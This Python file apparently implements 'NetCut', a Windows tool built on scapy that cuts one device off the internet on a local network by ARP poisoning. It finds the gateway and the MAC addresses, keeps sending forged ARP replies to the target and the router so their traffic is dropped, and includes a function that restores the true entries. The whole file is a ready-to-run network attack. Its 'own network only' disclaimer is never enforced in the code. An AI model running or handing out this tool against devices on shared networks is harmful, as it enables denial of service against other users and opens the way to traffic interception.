"""
NetCut — cut a device's internet on YOUR OWN LAN. NO extra hardware.

How it works (the classic ARP technique, same as the NetCut app):
your laptop is connected to the network like everyone else, so it
can send normal LAN frames — no monitor mode, no injection adapter.
It tells the target device "the router is at MY address" and tells
the router "the target is at MY address", then simply does not
forward anything. The target stays connected to the WiFi but its
internet dies. Stopping re-sends the true addresses and the target
comes back within seconds.

Needs: Npcap (free software) + scapy — because Windows only lets
programs send raw LAN frames through Npcap. Still zero hardware.

Use it only on your own network / devices you own.
"""

import re
import subprocess
import threading
import time


def parse_default_gateway(ipconfig_text):
    """
    Pull the default gateway IPv4 out of `ipconfig` output.

    Windows quirk: when IPv6 is on, the gateway line shows the IPv6
    address first and the IPv4 gateway sits alone on the next,
    indented line — so look at the following lines too, stopping at
    the next labelled field (the ones with ' . . . :' dots).
    """
    lines = ipconfig_text.splitlines()
    for i, line in enumerate(lines):
        if "default gateway" not in line.lower():
            continue
        for cand in [line] + lines[i + 1:i + 4]:
            if cand is not line and " . . ." in cand:
                break
            m = re.search(r"(\d+\.\d+\.\d+\.\d+)", cand)
            if m:
                return m.group(1)
    return None


def parse_route_gateway(route_text):
    """Fallback: the 0.0.0.0 row of `route print -4`."""
    for line in route_text.splitlines():
        parts = line.split()
        if (len(parts) >= 3 and parts[0] == "0.0.0.0"
                and parts[1] == "0.0.0.0"
                and re.fullmatch(r"\d+\.\d+\.\d+\.\d+", parts[2])):
            return parts[2]
    return None


def default_gateway():
    out = subprocess.run(["ipconfig"], capture_output=True, text=True,
                         timeout=15)
    gw = parse_default_gateway(out.stdout or "")
    if gw:
        return gw
    out = subprocess.run(["route", "print", "-4"], capture_output=True,
                         text=True, timeout=15)
    return parse_route_gateway(out.stdout or "")


def my_ip_and_mac_for(target_ip):
    """This machine's IP/MAC on the interface that reaches target_ip."""
    from scapy.all import conf
    route = conf.route.route(target_ip)
    iface, src_ip, _gw = route[0], route[1], route[2]
    mac = None
    try:
        from scapy.arch.windows import get_windows_if_list
        for i in get_windows_if_list():
            if i.get("name") == str(iface) or i.get("ips") and src_ip in i.get("ips", []):
                mac = i.get("mac")
                if mac:
                    break
    except Exception:
        pass
    if not mac:
        from scapy.all import get_if_hwaddr
        mac = get_if_hwaddr(iface)
    return str(iface), src_ip, mac


def mac_of(ip):
    """Resolve a LAN IP to a MAC via ping + ARP table."""
    subprocess.run(["ping", "-n", "1", "-w", "800", ip],
                   capture_output=True, timeout=5)
    out = subprocess.run(["arp", "-a", ip], capture_output=True,
                         text=True, timeout=10)
    m = re.search(r"([0-9a-fA-F]{2}(?:-[0-9a-fA-F]{2}){5})",
                  out.stdout or "")
    return m.group(1).replace("-", ":").upper() if m else None


def start_cut(target_ip, log=print):
    """
    Start cutting target_ip's internet. Returns a stop() callable
    that restores the true ARP entries. Raises with a plain reason
    when something needed is missing.
    """
    try:
        from scapy.all import ARP, Ether, sendp
    except ImportError as e:
        raise RuntimeError("scapy is not installed — run: "
                           "pip install -r requirements.txt") from e

    gateway_ip = default_gateway()
    if not gateway_ip:
        raise RuntimeError("could not find the default gateway "
                           "(are you connected to the network?)")
    iface, _src_ip, my_mac = my_ip_and_mac_for(target_ip)
    target_mac = mac_of(target_ip)
    gateway_mac = mac_of(gateway_ip)
    if not target_mac or not gateway_mac:
        raise RuntimeError("could not resolve target/gateway MAC "
                           "addresses on the LAN")

    log(f"[*] NetCut on {target_ip} ({target_mac}) via gateway "
        f"{gateway_ip} — no monitor hardware involved")
    stop_flag = {"stop": False}

    def poison():
        to_target = Ether(dst=target_mac, src=my_mac) / ARP(
            op=2, psrc=gateway_ip, hwsrc=my_mac,
            pdst=target_ip, hwdst=target_mac)
        to_gateway = Ether(dst=gateway_mac, src=my_mac) / ARP(
            op=2, psrc=target_ip, hwsrc=my_mac,
            pdst=gateway_ip, hwdst=gateway_mac)
        while not stop_flag["stop"]:
            sendp([to_target, to_gateway], iface=iface, verbose=False)
            time.sleep(2)

    t = threading.Thread(target=poison, daemon=True)
    t.start()

    def stop():
        stop_flag["stop"] = True
        restore_t = Ether(dst=target_mac, src=gateway_mac) / ARP(
            op=2, psrc=gateway_ip, hwsrc=gateway_mac,
            pdst=target_ip, hwdst=target_mac)
        restore_g = Ether(dst=gateway_mac, src=target_mac) / ARP(
            op=2, psrc=target_ip, hwsrc=target_mac,
            pdst=gateway_ip, hwdst=gateway_mac)
        for _ in range(3):
            sendp([restore_t, restore_g], iface=iface, verbose=False)
            time.sleep(0.3)
        log(f"[*] NetCut stopped — {target_ip} restored")

    return stop
